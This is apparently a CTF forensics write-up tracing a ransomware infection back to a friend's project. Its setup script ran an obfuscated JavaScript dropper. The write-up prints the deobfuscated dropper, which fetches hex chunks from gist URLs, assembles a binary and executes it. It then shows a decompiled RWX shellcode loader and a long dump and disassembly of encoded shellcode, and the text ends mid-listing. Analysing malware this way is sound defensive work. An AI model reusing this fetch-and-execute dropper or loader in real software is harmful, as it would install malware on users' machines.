## Shiunji Ouka
### description
  I kinda wanted to try out a project my friend made,
  so I downloaded it into my machine and followed the project guide exactly.
  But out of nowhere, I couldn’t open one of my important document files.
  WTF is happening?

  download link: https://drive.google.com/file/d/1_NQBSTmxrlTlKRmCQdAtAqNiLVe9ZRW-/view?usp=sharing
  
  password : `73c1818c4ee40dcc567fb5457f3ff9199714ee7272df573a59ae40113064b889`

### proof-of-concept

analyze it using FTK Imager.

![alt text](images/{730B095F-E223-423B-9BB2-CD30A022532F}.png)

on the user's home directory we directly found the bash history file that indicates that user run `init.sh` file from directory `Project/ctf-book`. But we also know that the directory is already deleted from the VM. So we need to find the source of the ctf-book project.

you can look at the firefox cache. some of it may be encrypted because of the ransomware but you can try to look to another file that store the firefox search/visit history

![alt text](images/{9297683A-59C8-440E-BFD1-464AD43B3AEB}.png)

#### Dropper:
after we found the source of the project, we can try to look again in the bash history. the user did run init.sh file and its exist on the github repository of the project.

```sh
set -e

python3 -m pip install -r requirements.txt
node static/admin/js/util.js
```
the init.sh install python packages and run 'util.js' file.
the util.js store a malicious obfuscated javascript code that we need to deobfuscate to understand what it did.

here we can use https://obf-io.deobfuscate.io/

```js
const https = require("https");
const fs = require("fs");
const {
  execFile
} = require("child_process");
const parts = ["https://gist.githubusercontent.com/jonscafe/9b3286a168761a3dc965564a36606d95/raw/bae04c6e35a3836c4eb959d07c0c1ae85997c89a/1.9f922577a06e974372f59d2bbe47378ac63271a5395ffa65ec4ab91347ef9308.hex", "https://gist.githubusercontent.com/jonscafe/9b3286a168761a3dc965564a36606d95/raw/bae04c6e35a3836c4eb959d07c0c1ae85997c89a/2.06903ec7949afef8bd58daefd81d90b2ce2e6b497835f11f493fb359f009832b.hex", "https://gist.githubusercontent.com/jonscafe/9b3286a168761a3dc965564a36606d95/raw/bae04c6e35a3836c4eb959d07c0c1ae85997c89a/3.46d7d7d3d325461b30871707db3055522c4351d85ca54f856a184d885f1b5089.hex", "https://gist.githubusercontent.com/jonscafe/9b3286a168761a3dc965564a36606d95/raw/bae04c6e35a3836c4eb959d07c0c1ae85997c89a/4.31d1f30def7416643c22635ef28680c38a688c5f3f501aa9aacf93cbedf587cc.hex"];
function fetchHex(_0x120e4c) {
  return new Promise((_0x3ad3a4, _0x4d820e) => {
    https.get(_0x120e4c, _0x98d5d => {
      let _0x27b5af = '';
      _0x98d5d.on("data", _0x20f13f => _0x27b5af += _0x20f13f);
      _0x98d5d.on("end", () => _0x3ad3a4(_0x27b5af.trim()));
    }).on("error", _0x4d820e);
  });
}
(async () => {
  try {
    let _0x5c9ce9 = '';
    for (const _0x4f07dd of parts) {
      const _0x203849 = await fetchHex(_0x4f07dd);
      _0x5c9ce9 += _0x203849;
    }
    const _0x2b6811 = Buffer.from(_0x5c9ce9, "hex");
    fs.writeFileSync("./sc0d64", _0x2b6811);
    fs.chmodSync("./sc0d64", 493);
    const _0x44aac8 = execFile("./sc0d64", {
      "stdio": "inherit"
    }, _0x2a2495 => {
      if (_0x2a2495) {
        console.error('' + _0x2a2495);
      }
    });
    _0x44aac8.on("exit", _0x3ae137 => {
      console.log("exit code " + _0x3ae137);
      fs.unlinkSync("./sc0d64");
      console.log("clean");
    });
  } catch (_0xe52ae3) {
    console.error("Error: " + _0xe52ae3);
  }
})();
```
the javascript retrieve four hex raw data from gist.github.com, concatenated it into a binary and run it

#### Ransomware:
after retrieving the malware we can proceed to reverse-engineer it to understand what it did and how can we recover the important document

first of all find out what kind of binary is that
![alt text](images/image.png)

its a x86_64 binary (64-bit)

```C
// decompiled code:
__int64 __fastcall main(__int64 a1, char **a2, char **a3)
{
  void *v3; // rax
  void *v4; // rbx
  void *v5; // r12
  void (__fastcall *v6)(__int64, void *, __int64); // rbp
  void (__fastcall *v7)(_QWORD); // rbx
  __int64 v8; // rax
  void (*v9)(void); // r12

  if ( !(unsigned int)sub_14E0(a1, a2, a3) )
  {
    puts("cancelled");
    return 0LL;
  }
  v3 = dlopen("libc.so.6", 1);
  v4 = v3;
  if ( v3 )
  {
    v5 = dlsym(v3, "mmap");
    v6 = (void (__fastcall *)(__int64, void *, __int64))dlsym(v4, "memcpy");
    v7 = (void (__fastcall *)(_QWORD))dlsym(v4, "exit");
    if ( v6 == 0LL || v5 == 0LL || !v7 )
    {
      fwrite("Failed to resolve required symbols.\n", 1uLL, 0x24uLL, stderr);
    }
    else
    {
      v8 = ((__int64 (__fastcall *)(_QWORD, __int64, __int64, __int64, __int64, _QWORD))v5)(
             0LL,
             1224LL,
             7LL,
             34LL,
             0xFFFFFFFFLL,
             0LL);
      v9 = (void (*)(void))v8;
      if ( v8 != -1 )
      {
        v6(v8, &unk_4020, 1224LL);
        v9();
        v7(0LL);
        return 0LL;
      }
      perror("mmap");
    }
  }
  else
  {
    fwrite("Failed to load libc\n", 1uLL, 0x14uLL, stderr);
  }
  return 1LL;
}
```
this code snipped shows a "loader" that is taking a blob of bytes (a shellcode) from unk_4020, mapping a fresh chunk of memory with read/write/execute permissions, copying the bytes in aligned fashion into that region, and then jumping into it

the program will mmap a 0x160-byte region with R/W/X permissions
```C
v4 = (void (*)(void))
     mmap(0,            // let the kernel choose the address
          0x160,        // length = 352 bytes
          7,            // PROT_READ | PROT_WRITE | PROT_EXEC
          34,           // MAP_PRIVATE | MAP_ANONYMOUS
          -1,           // no file descriptor
          0);
```

the mapped code will executed using by calling v6() function

this is the content of unk_4020
![alt text](images/{1E55E6CB-8E4C-4F5B-8B5F-341153E6FF56}.png)

we can take the value as its a shellcode

```r
48 31 C9 48 81 E9 6C FF FF FF 48 8D 05 EF FF FF FF 48 BB FF CB 1C 8A F0 83 F2 15 48 31 58 27 48 2D F8 FF FF FF E2 F4 B7 73 33 E8 99 ED DD 66 97 CB 85 DA A4 DC A0 73 97 E6 7F DE AE D1 1A 6E FB CB 1C EF 93 EB 9D 35 D8 A8 54 E6 C0 E2 B5 2C 8A 86 65 CB 84 DA 8B 54 91 AA 4B BB 87 E1 C1 5F CF 82 5B B3 8A CF BA 57 CC 91 5F F2 87 DA AA 47 90 A9 5B E6 99 CC C0 4F 86 A9 2E BA 97 DA C1 5F CA A8 54 D8 86 D9 C1 5F 97 A8 5B E2 C5 CF 9F 7D 97 AE 71 BB 98 E7 B1 20 88 A8 71 E6 84 E2 AA 47 8F AF 71 DC 8A CF 9F 5B 8F A8 5B E2 9C E0 9C 58 98 AA 4B BB 87 E1 C1 5F CF 82 59 C4 80 E0 B5 7D 93 A8 75 F2 98 E1 B5 71 89 A8 71 E6 C0 E2 B5 24 85 87 5B BB 86 D9 B5 43 85 84 2E D0 89 E1 C0 25 98 92 2F C0 C5 E0 BA 47 89 91 2F C0 98 E0 B5 7D CA 87 71 E2 98 E6 9F 24 97 AF 5F BF 99 DA A5 5B 8D 91 4B BF 9B E0 8B 57 8F A9 44 C8 86 E0 9C 44 98 91 5B DC 9D DA AA 43 8C AF 5A B3 99 DA A5 5B 8D 91 4B BF 9B CC C0 4F 86 A9 2E BA 97 DA C1 5F CA A8 54 D8 86 D9 C1 5F 97 A8 5B E2 C5 CF 9F 7D 97 AE 71 BB 98 E7 B1 20 88 A8 71 E6 84 E2 AA 47 8F AF 71 DC 8A CA B5 79 8B A8 5B B3 89 E7 B1 57 88 92 4B D8 9B E2 A5 20 91 84 2E D0 89 E1 C0 25 98 A8 2E DC 9A E0 9F 43 CF A8 65 C8 80 E1 AA 57 89 A8 72 DB 97 E7 B5 2C 8D 91 4B BF 96 DA 9C 79 CF 91 44 C7 97 DA AA 58 98 AF 5B C3 C7 E0 B6 24 88 92 44 D8 9F E1 B5 79 96 87 70 C8 98 E7 B5 72 90 A8 54 EE 9B CF 9F 71 93 AF 54 C8 C3 E7 A5 79 94 80 5B B3 8A CF 9F 71 93 AF 54 DC 80 D9 B1 72 8F 80 4F BF 87 E7 C3 2C 94 AA 44 C3 80 CC C0 66 C6 92 72 E6 C0 D9 AA 58 8A 91 72 C0 86 E1 A5 7D 93 AE 5F ED 99 CE B6 71 94 85 5B CC 9A CE 88 4C CB 86 48 E9 89 CD B5 50 88 91 76 C3 88 D9 B5 5C CD 85 66 CB 8A CD 98 50 CD 92 48 E2 98 DA 98 5C CF 84 48 E6 99 DA A6 44 86 91 58 CB C5 CD A6 40 CA 86 66 EE 9A CE 88 53 92 86 76 C0 98 CD C0 47 93 86 58 C4 99 CD A5 40 87 91 75 C3 80 CC C0 5F 97 92 2E FE 9C E1 9F 44 C6 91 5B DC 9D DA AA 43 8C AF 5A B3 99 DA A5 5B 8D 91 4B BF 9B C8 B1 7E C8 91 4B BF 9A D3 A5 6D 97 A9 4B C0 9B DA A1 57 94 87 5B F9 83 E2 AA 4C C9 9A 2E E6 87 E2 B5 43 86 80 5B CC 83 D9 C0 2C 86 AA 44 D8 9F E1 AA 58 8A 9A 49 DC A4 C8 B5 66 8F 87 5B BB 86 D9 B5 43 85 87 77 C4 B3 D2 8B 7D 8F AF 75 E1 83 DA 9F 53 95 AA 2E DC 85 D9 B1 7E 8A 91 4B BF 9A E0 9C 79 88 AF 5B B3 89 C8 B1 7E 8A AF 44 C8 9B DA AA 47 93 80 54 C8 98 D9 B5 47 8F A9 71 E9 85 D6 B7 61 BB 9E 66 E9 9F CE A6 5C CB 80 4F BF 87 DA A5 47 94 91 44 C3 9F C8 A1 20 CE A8 5B D8 98 E7 B5 40 90 91 5F E1 82 E0 B5 53 94 91 5B E6 85 D9 8B 20 AE 98 2C C4 A4 CD 8B 72 87 86 76 ED 80 CF 9C 57 97 91 5B D8 9C E0 9B 72 8F 87 71 D0 80 E1 9F 53 8C AA 44 FA 9C C8 B1 7E 8F 80 2C C4 80 E0 B5 7D 93 A8 75 E2 98 E1 B5 71 89 A8 71 E6 C0 E2 B5 24 85 87 77 CC B6 D6 8B 7D 8D 80 4F F2 84 E1 C0 47 93 A8 65 BF B4 D2 99 58 90 AA 44 D3 80 CF B5 5F 97 92 2E FE 9C E1 9F 44 8F 87 71 DC 85 DA C1 5F CA A8 54 D8 86 E0 9B 72 8F 87 71 D0 80 E1 9F 53 8C AA 44 FA 9C C8 B1 7E C8 9C 2E D3 85 E7 C1 5F 8F AF 5B DC 96 DA 9C 79 CF 91 44 C7 9F E2 AA 4C C9 9B 44 D8 99 C8 B6 50 CD 80 4F FE 9C E1 9F 58 90 91 75 BF 89 D9 A5 53 94 93 2E C0 C5 E7 B5 43 85 80 5F E1 83 E2 8B 6D 8F AF 76 E5 C9 E7 B5 5C 90 86 48 D3 80 C8 A1 7E 98 91 71 B3 89 CA B5 4C 98 AA 4B BE 97 E0 B1 20 86 91 2E F2 86 DA 9B 72 96 80 75 C3 80 CA B5 79 92 82 5B D3 85 E2 AA 5B 99 91 71 E6 83 D9 A1 72 8F 82 5B CC 85 D9 B1 57 92 87 72 C4 C0 DA AA 44 90 80 4F BF 8A E7 B4 2C 85 AA 44 FA 9C D3 B6 50 88 86 76 DB 81 CE A6 54 86 85 5A BA C7 C8 BA 54 89 82 70 C0 B6 D2 A7 47 B1 99 4F BF C0 E6 BA 44 96 80 4F BF C3 E0 9F 79 CF 91 4A B3 C0 D9 AA 7D CF 80 5F C0 C5 E1 C1 40 98 AA 5B CC C2 D9 A1 57 96 91 4B DC 85 CA BA 5F 97 A9 72 C4 86 E1 A5 43 94 82 5B C0 C5 CA B5 61 93 AA 4B E1 99 C8 A1 76 C2 EC 3C F6 D0 E1 93 66 9A FD 28 AA DD E7 D2 69 DF A9 7D F9 98 83 A4 42 AB 95 76 B1 A8 8C F7 15 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
```
we can view what the shellcode do in asm by using `ndisasm`. we know that it was 64 bit binary. so try using `ndisasm -b 64`

```r
# initial setup of shellcode
00000000  4831C9            xor rcx,rcx
00000003  4881E96CFFFFFF    sub rcx,0xffffffffffffff6c
0000000A  488D05EFFFFFFF    lea rax,[rel 0x0]
00000011  48BBFFCB1C8AF083  mov rbx,0x15f283f08a1ccbff
         -F215
0000001B  48315827          xor [rax+0x27],rbx
0000001F  482DF8FFFFFF      sub rax,0xfffffffffffffff8
00000025  E2F4              loop 0x1b
# xored shellcode
00000027  B773              mov bh,0x73
00000029  33E8              xor ebp,eax
0000002B  99                cdq
0000002C  ED                in eax,dx
0000002D  DD6697            frstor [rsi-0x69]
00000030  CB                retf
00000031  85DA              test edx,ebx
00000033  A4                movsb
00000034  DCA07397E67F      fsub qword [rax+0x7fe69773]
0000003A  DEAED11A6EFB      fisubr word [rsi-0x491e52f]
00000040  CB                retf
00000041  1CEF              sbb al,0xef
00000043  93                xchg eax,ebx
00000044  EB9D              jmp short 0xffffffffffffffe3
00000046  35D8A854E6        xor eax,0xe654a8d8
0000004B  C0E2B5            shl dl,byte 0xb5
0000004E  2C8A              sub al,0x8a
00000050  8665CB            xchg ah,[rbp-0x35]
00000053  84DA              test dl,bl
00000055  8B5491AA          mov edx,[rcx+rdx*4-0x56]
00000059  4BBB87E1C15FCF82  mov r11,0xb35b82cf5fc1e187
         -5BB3
00000063  8ACF              mov cl,bh
00000065  BA57CC915F        mov edx,0x5f91cc57
0000006A  F287DA            repne xchg ebx,edx
0000006D  AA                stosb
0000006E  4790              xchg eax,r8d
00000070  A95BE699CC        test eax,0xcc99e65b
00000075  C04F86A9          ror byte [rdi-0x7a],byte 0xa9
00000079  2EBA97DAC15F      cs mov edx,0x5fc1da97
0000007F  CAA854            retf 0x54a8
00000082  D886D9C15F97      fadd dword [rsi-0x68a03e27]
00000088  A85B              test al,0x5b
0000008A  E2C5              loop 0x51
0000008C  CF                iret
0000008D  9F                lahf
0000008E  7D97              jnl 0x27
00000090  AE                scasb
00000091  71BB              jno 0x4e
00000093  98                cwde
00000094  E7B1              out 0xb1,eax
00000096  2088A871E684      and [rax-0x7b198e58],cl
0000009C  E2AA              loop 0x48
0000009E  47                rex.rxb
0000009F  8F                db 0x8f
000000A0  AF                scasd
000000A1  71DC              jno 0x7f
000000A3  8ACF              mov cl,bh
000000A5  9F                lahf
000000A6  5B                pop rbx
000000A7  8F                db 0x8f
000000A8  A85B              test al,0x5b
000000AA  E29C              loop 0x48
000000AC  E09C              loopne 0x4a
000000AE  58                pop rax
000000AF  98                cwde
000000B0  AA                stosb
000000B1  4BBB87E1C15FCF82  mov r11,0xc45982cf5fc1e187
         -59C4
000000BB  80E0B5            and al,0xb5
000000BE  7D93              jnl 0x53
000000C0  A875              test al,0x75
000000C2  F298              repne cwde
000000C4  E1B5              loope 0x7b
000000C6  7189              jno 0x51
000000C8  A871              test al,0x71
000000CA  E6C0              out 0xc0,al
000000CC  E2B5              loop 0x83
000000CE  2485              and al,0x85
000000D0  875BBB            xchg ebx,[rbx-0x45]
000000D3  86D9              xchg bl,cl
000000D5  B543              mov ch,0x43
000000D7  85842ED089E1C0    test [rsi+rbp-0x3f1e7630],eax
000000DE  2598922FC0        and eax,0xc02f9298
000000E3  C5                db 0xc5
000000E4  E0BA              loopne 0xa0
000000E6  4789912FC098E0    mov [r9-0x1f673fd1],r10d
000000ED  B57D              mov ch,0x7d
000000EF  CA8771            retf 0x7187
000000F2  E298              loop 0x8c
000000F4  E69F              out 0x9f,al
000000F6  2497              and al,0x97
000000F8  AF                scasd
000000F9  5F                pop rdi
000000FA  BF99DAA55B        mov edi,0x5ba5da99
000000FF  8D914BBF9BE0      lea edx,[rcx-0x1f6440b5]
00000105  8B578F            mov edx,[rdi-0x71]
00000108  A944C886E0        test eax,0xe086c844
0000010D  9C                pushf
0000010E  4498              cwde
00000110  91                xchg eax,ecx
00000111  5B                pop rbx
00000112  DC9DDAAA438C      fcomp qword [rbp-0x73bc5526]
00000118  AF                scasd
00000119  5A                pop rdx
0000011A  B399              mov bl,0x99
0000011C  DAA55B8D914B      fisub dword [rbp+0x4b918d5b]
00000122  BF9BCCC04F        mov edi,0x4fc0cc9b
00000127  86A92EBA97DA      xchg ch,[rcx-0x256845d2]
0000012D  C15FCAA8          rcr dword [rdi-0x36],byte 0xa8
00000131  54                push rsp
00000132  D886D9C15F97      fadd dword [rsi-0x68a03e27]
00000138  A85B              test al,0x5b
0000013A  E2C5              loop 0x101
0000013C  CF                iret
0000013D  9F                lahf
0000013E  7D97              jnl 0xd7
00000140  AE                scasb
00000141  71BB              jno 0xfe
00000143  98                cwde
00000144  E7B1              out 0xb1,eax
00000146  2088A871E684      and [rax-0x7b198e58],cl
0000014C  E2AA              loop 0xf8
0000014E  47                rex.rxb
0000014F  8F                db 0x8f
00000150  AF                scasd
00000151  71DC              jno 0x12f
00000153  8ACA              mov cl,dl
00000155  B579              mov ch,0x79
00000157  8BA85BB389E7      mov ebp,[rax-0x18764ca5]
0000015D  B157              mov cl,0x57
0000015F  88924BD89BE2      mov [rdx-0x1d6427b5],dl
00000165  A5                movsd
00000166  2091842ED089      and [rcx-0x762fd17c],dl
0000016C  E1C0              loope 0x12e
0000016E  2598A82EDC        and eax,0xdc2ea898
00000173  9A                db 0x9a
00000174  E09F              loopne 0x115
00000176  43CF              iret
00000178  A865              test al,0x65
0000017A  C880E1AA          enter 0xe180,0xaa
0000017E  57                push rdi
0000017F  89A872DB97E7      mov [rax-0x1868248e],ebp
00000185  B52C              mov ch,0x2c
00000187  8D914BBF96DA      lea edx,[rcx-0x256940b5]
0000018D  9C                pushf
0000018E  79CF              jns 0x15f
00000190  91                xchg eax,ecx
00000191  44                rex.r
00000192  C7                db 0xc7
00000193  97                xchg eax,edi
00000194  DAAA5898AF5B      fisubr dword [rdx+0x5baf9858]
0000019A  C3                ret
0000019B  C7                db 0xc7
0000019C  E0B6              loopne 0x154
0000019E  2488              and al,0x88
000001A0  92                xchg eax,edx
000001A1  44D89FE1B57996    fcomp dword [rdi-0x69864a1f]
000001A8  8770C8            xchg esi,[rax-0x38]
000001AB  98                cwde
000001AC  E7B5              out 0xb5,eax
000001AE  7290              jc 0x140
000001B0  A854              test al,0x54
000001B2  EE                out dx,al
000001B3  9BCF              wait iret
000001B5  9F                lahf
000001B6  7193              jno 0x14b
000001B8  AF                scasd
000001B9  54                push rsp
000001BA  C8C3E7A5          enter 0xe7c3,0xa5
000001BE  7994              jns 0x154
000001C0  805BB38A          sbb byte [rbx-0x4d],0x8a
000001C4  CF                iret
000001C5  9F                lahf
000001C6  7193              jno 0x15b
000001C8  AF                scasd
000001C9  54                push rsp
000001CA  DC80D9B1728F      fadd qword [rax-0x708d4e27]
000001D0  804FBF87          or byte [rdi-0x41],0x87
000001D4  E7C3              out 0xc3,eax
000001D6  2C94              sub al,0x94
000001D8  AA                stosb
000001D9  44C3              ret
000001DB  80CCC0            or ah,0xc0
000001DE  66                o16
000001DF  C6                db 0xc6
000001E0  92                xchg eax,edx
000001E1  72E6              jc 0x1c9
000001E3  C0D9AA            rcr cl,byte 0xaa
000001E6  58                pop rax
000001E7  8A9172C086E1      mov dl,[rcx-0x1e793f8e]
000001ED  A5                movsd
000001EE  7D93              jnl 0x183
000001F0  AE                scasb
000001F1  5F                pop rdi
000001F2  ED                in eax,dx
000001F3  99                cdq
000001F4  CE                db 0xce
000001F5  B671              mov dh,0x71
000001F7  94                xchg eax,esp
000001F8  855BCC            test [rbx-0x34],ebx
000001FB  9A                db 0x9a
000001FC  CE                db 0xce
000001FD  884CCB86          mov [rbx+rcx*8-0x7a],cl
00000201  48E989CDB550      jmp qword 0x50b5cf90
00000207  889176C388D9      mov [rcx-0x26773c8a],dl
0000020D  B55C              mov ch,0x5c
0000020F  CD85              int 0x85
00000211  66CB              retfw
00000213  8ACD              mov cl,ch
00000215  98                cwde
00000216  50                push rax
00000217  CD92              int 0x92
00000219  48E298            o64 loop 0x1b4
0000021C  DA985CCF8448      ficomp dword [rax+0x4884cf5c]
00000222  E699              out 0x99,al
00000224  DAA644869158      fisub dword [rsi+0x58918644]
0000022A  CB                retf
0000022B  C5                db 0xc5
0000022C  CDA6              int 0xa6
0000022E  40CA8666          retf 0x6686
00000232  EE                out dx,al
00000233  9A                db 0x9a
00000234  CE                db 0xce
00000235  885392            mov [rbx-0x6e],dl
00000238  8676C0            xchg dh,[rsi-0x40]
0000023B  98                cwde
0000023C  CDC0              int 0xc0
0000023E  4793              xchg eax,r11d
00000240  8658C4            xchg bl,[rax-0x3c]
00000243  99                cdq
00000244  CDA5              int 0xa5
00000246  40879175C380CC    xchg edx,[rcx-0x337f3c8b]
0000024D  C05F9792          rcr byte [rdi-0x69],byte 0x92
00000251  2E                cs
00000252  FE                db 0xfe
00000253  9C                pushf
00000254  E19F              loope 0x1f5
00000256  44                rex.r
00000257  C6                db 0xc6
00000258  91                xchg eax,ecx
00000259  5B                pop rbx
0000025A  DC9DDAAA438C      fcomp qword [rbp-0x73bc5526]
00000260  AF                scasd
00000261  5A                pop rdx
00000262  B399              mov bl,0x99
00000264  DAA55B8D914B      fisub dword [rbp+0x4b918d5b]
0000026A  BF9BC8B17E        mov edi,0x7eb1c89b
0000026F  C8914BBF          enter 0x4b91,0xbf
00000273  9A                db 0x9a
00000274  D3A56D97A94B      shl dword [rbp+0x4ba9976d],cl
0000027A  C09BDAA1579487    rcr byte [rbx-0x6ba85e26],byte 0x87
00000281  5B                pop rbx
00000282  F9                stc
00000283  83E2AA            and edx,byte -0x56
00000286  4CC9              o64 leave
00000288  9A                db 0x9a
00000289  2EE687            cs out 0x87,al
0000028C  E2B5              loop 0x243
0000028E  4386805BCC83D9    xchg al,[r8-0x267c33a5]
00000295  C02C86AA          shr byte [rsi+rax*4],byte 0xaa
00000299  44D89FE1AA588A    fcomp dword [rdi-0x75a7551f]
000002A0  9A                db 0x9a
000002A1  49DCA4C8B5668F87  o64 fsub qword [r8+rcx*8-0x7870994b]
000002A9  5B                pop rbx
000002AA  BB86D9B543        mov ebx,0x43b5d986
000002AF  858777C4B3D2      test [rdi-0x2d4c3b89],eax
000002B5  8B7D8F            mov edi,[rbp-0x71]
000002B8  AF                scasd
000002B9  75E1              jnz 0x29c
000002BB  83DA9F            sbb edx,byte -0x61
000002BE  53                push rbx
000002BF  95                xchg eax,ebp
000002C0  AA                stosb
000002C1  2EDC85D9B17E8A    fadd qword [cs:rbp-0x75814e27]
000002C8  91                xchg eax,ecx
000002C9  4BBF9AE09C7988AF  mov r15,0xb35baf88799ce09a
         -5BB3
000002D3  89C8              mov eax,ecx
000002D5  B17E              mov cl,0x7e
000002D7  8AAF44C89BDA      mov ch,[rdi-0x256437bc]
000002DD  AA                stosb
000002DE  4793              xchg eax,r11d
000002E0  8054C898D9        adc byte [rax+rcx*8-0x68],0xd9
000002E5  B547              mov ch,0x47
000002E7  8F                db 0x8f
000002E8  A971E985D6        test eax,0xd685e971
000002ED  B761              mov bh,0x61
000002EF  BB9E66E99F        mov ebx,0x9fe9669e
000002F4  CE                db 0xce
000002F5  A6                cmpsb
000002F6  5C                pop rsp
000002F7  CB                retf
000002F8  804FBF87          or byte [rdi-0x41],0x87
000002FC  DAA547949144      fisub dword [rbp+0x44919447]
00000302  C3                ret
00000303  9F                lahf
00000304  C8A120CE          enter 0x20a1,0xce
00000308  A85B              test al,0x5b
0000030A  D898E7B54090      fcomp dword [rax-0x6fbf4a19]
00000310  91                xchg eax,ecx
00000311  5F                pop rdi
00000312  E182              loope 0x296
00000314  E0B5              loopne 0x2cb
00000316  53                push rbx
00000317  94                xchg eax,esp
00000318  91                xchg eax,ecx
00000319  5B                pop rbx
0000031A  E685              out 0x85,al
0000031C  D9                db 0xd9
0000031D  8B20              mov esp,[rax]
0000031F  AE                scasb
00000320  98                cwde
00000321  2CC4              sub al,0xc4
00000323  A4                movsb
00000324  CD8B              int 0x8b
00000326  7287              jc 0x2af
00000328  8676ED            xchg dh,[rsi-0x13]
0000032B  80CF9C            or bh,0x9c
0000032E  57                push rdi
0000032F  97                xchg eax,edi
00000330  91                xchg eax,ecx
00000331  5B                pop rbx
00000332  D89CE09B728F87    fcomp dword [rax-0x78708d65]
00000339  71D0              jno 0x30b
0000033B  80E19F            and cl,0x9f
0000033E  53                push rbx
0000033F  8CAA44FA9CC8      mov [rdx-0x376305bc],gs
00000345  B17E              mov cl,0x7e
00000347  8F802CC480E0      pop qword [rax-0x1f7f3bd4]
0000034D  B57D              mov ch,0x7d
0000034F  93                xchg eax,ebx
00000350  A875              test al,0x75
00000352  E298              loop 0x2ec
00000354  E1B5              loope 0x30b
00000356  7189              jno 0x2e1
00000358  A871              test al,0x71
0000035A  E6C0              out 0xc0,al
0000035C  E2B5              loop 0x313
0000035E  2485              and al,0x85
00000360  8777CC            xchg esi,[rdi-0x34]
00000363  B6D6              mov dh,0xd6
00000365  8B7D8D            mov edi,[rbp-0x73]
00000368  804FF284          or byte [rdi-0xe],0x84
0000036C  E1C0              loope 0x32e
0000036E  4793              xchg eax,r11d
00000370  A865              test al,0x65
00000372  BFB4D29958        mov edi,0x5899d2b4
00000377  90                nop
00000378  AA                stosb
00000379  44D380CFB55F97    rol dword [rax-0x68a04a31],cl
00000380  92                xchg eax,edx
00000381  2E                cs
00000382  FE                db 0xfe
00000383  9C                pushf
00000384  E19F              loope 0x325
00000386  448F8771DC85DA    pop qword [rdi-0x257a238f]
0000038D  C15FCAA8          rcr dword [rdi-0x36],byte 0xa8
00000391  54                push rsp
00000392  D886E09B728F      fadd dword [rsi-0x708d6420]
00000398  8771D0            xchg esi,[rcx-0x30]
0000039B  80E19F            and cl,0x9f
0000039E  53                push rbx
0000039F  8CAA44FA9CC8      mov [rdx-0x376305bc],gs
000003A5  B17E              mov cl,0x7e
000003A7  C89C2ED3          enter 0x2e9c,0xd3
000003AB  85E7              test edi,esp
000003AD  C15F8FAF          rcr dword [rdi-0x71],byte 0xaf
000003B1  5B                pop rbx
000003B2  DC96DA9C79CF      fcom qword [rsi-0x30866326]
000003B8  91                xchg eax,ecx
000003B9  44                rex.r
000003BA  C7                db 0xc7
000003BB  9F                lahf
000003BC  E2AA              loop 0x368
000003BE  4CC9              o64 leave
000003C0  9B44D899C8B650CD  wait fcomp dword [rcx-0x32af4938]
000003C8  804FFE9C          or byte [rdi-0x2],0x9c
000003CC  E19F              loope 0x36d
000003CE  58                pop rax
000003CF  90                nop
000003D0  91                xchg eax,ecx
000003D1  75BF              jnz 0x392
000003D3  89D9              mov ecx,ebx
000003D5  A5                movsd
000003D6  53                push rbx
000003D7  94                xchg eax,esp
000003D8  93                xchg eax,ebx
000003D9  2EC0C5E7          cs rol ch,byte 0xe7
000003DD  B543              mov ch,0x43
000003DF  85805FE183E2      test [rax-0x1d7c1ea1],eax
000003E5  8B6D8F            mov ebp,[rbp-0x71]
000003E8  AF                scasd
000003E9  76E5              jna 0x3d0
000003EB  C9                leave
000003EC  E7B5              out 0xb5,eax
000003EE  5C                pop rsp
000003EF  90                nop
000003F0  8648D3            xchg cl,[rax-0x2d]
000003F3  80C8A1            or al,0xa1
000003F6  7E98              jng 0x390
000003F8  91                xchg eax,ecx
000003F9  71B3              jno 0x3ae
000003FB  89CA              mov edx,ecx
000003FD  B54C              mov ch,0x4c
000003FF  98                cwde
00000400  AA                stosb
00000401  4BBE97E0B1208691  mov r14,0xf22e918620b1e097
         -2EF2
0000040B  86DA              xchg bl,dl
0000040D  9B7296            wait jc 0x3a6
00000410  8075C380          xor byte [rbp-0x3d],0x80
00000414  CAB579            retf 0x79b5
00000417  92                xchg eax,edx
00000418  82                db 0x82
00000419  5B                pop rbx
0000041A  D385E2AA5B99      rol dword [rbp-0x66a4551e],cl
00000420  91                xchg eax,ecx
00000421  71E6              jno 0x409
00000423  83D9A1            sbb ecx,byte -0x5f
00000426  728F              jc 0x3b7
00000428  82                db 0x82
00000429  5B                pop rbx
0000042A  CC                int3
0000042B  85D9              test ecx,ebx
0000042D  B157              mov cl,0x57
0000042F  92                xchg eax,edx
00000430  8772C4            xchg esi,[rdx-0x3c]
00000433  C0DAAA            rcr dl,byte 0xaa
00000436  4490              nop
00000438  804FBF8A          or byte [rdi-0x41],0x8a
0000043C  E7B4              out 0xb4,eax
0000043E  2C85              sub al,0x85
00000440  AA                stosb
00000441  44FA              cli
00000443  9C                pushf
00000444  D3                db 0xd3
00000445  B650              mov dh,0x50
00000447  888676DB81CE      mov [rsi-0x317e248a],al
0000044D  A6                cmpsb
0000044E  54                push rsp
0000044F  86855ABAC7C8      xchg al,[rbp-0x373845a6]
00000455  BA54898270        mov edx,0x70828954
0000045A  C0                db 0xc0
0000045B  B6D2              mov dh,0xd2
0000045D  A7                cmpsd
0000045E  47B199            mov r9b,0x99
00000461  4FBFC0E6BA449680  mov r15,0xbf4f809644bae6c0
         -4FBF
0000046B  C3                ret
0000046C  E09F              loopne 0x40d
0000046E  79CF              jns 0x43f
00000470  91                xchg eax,ecx
00000471  4AB3C0            o64 mov bl,0xc0
00000474  D9AA7DCF805F      fldcw [rdx+0x5f80cf7d]
0000047A  C0C5E1            rol ch,byte 0xe1
0000047D  C14098AA          rol dword [rax-0x68],byte 0xaa
00000481  5B                pop rbx
00000482  CC                int3
00000483  C2D9A1            ret 0xa1d9
00000486  57                push rdi
00000487  96                xchg eax,esi
00000488  91                xchg eax,ecx
00000489  4BDC85CABA5F97    o64 fadd qword [r13-0x68a04536]
00000490  A972C486E1        test eax,0xe186c472
00000495  A5                movsd
00000496  4394              xchg eax,r12d
00000498  82                db 0x82
00000499  5B                pop rbx
0000049A  C0C5CA            rol ch,byte 0xca
0000049D  B561              mov ch,0x61
0000049F  93                xchg eax,ebx
000004A0  AA                stosb
000004A1  4BE199            o64 loope 0x43d
000004A4  C8A176C2          enter 0x76a1,0xc2
000004A8  EC                in al,dx
000004A9  3CF6              cmp al,0xf6
000004AB  D0E1              shl cl,1
000004AD  93                xchg eax,ebx
000004AE  66                o16
000004AF  9A                db 0x9a
000004B0  FD                std
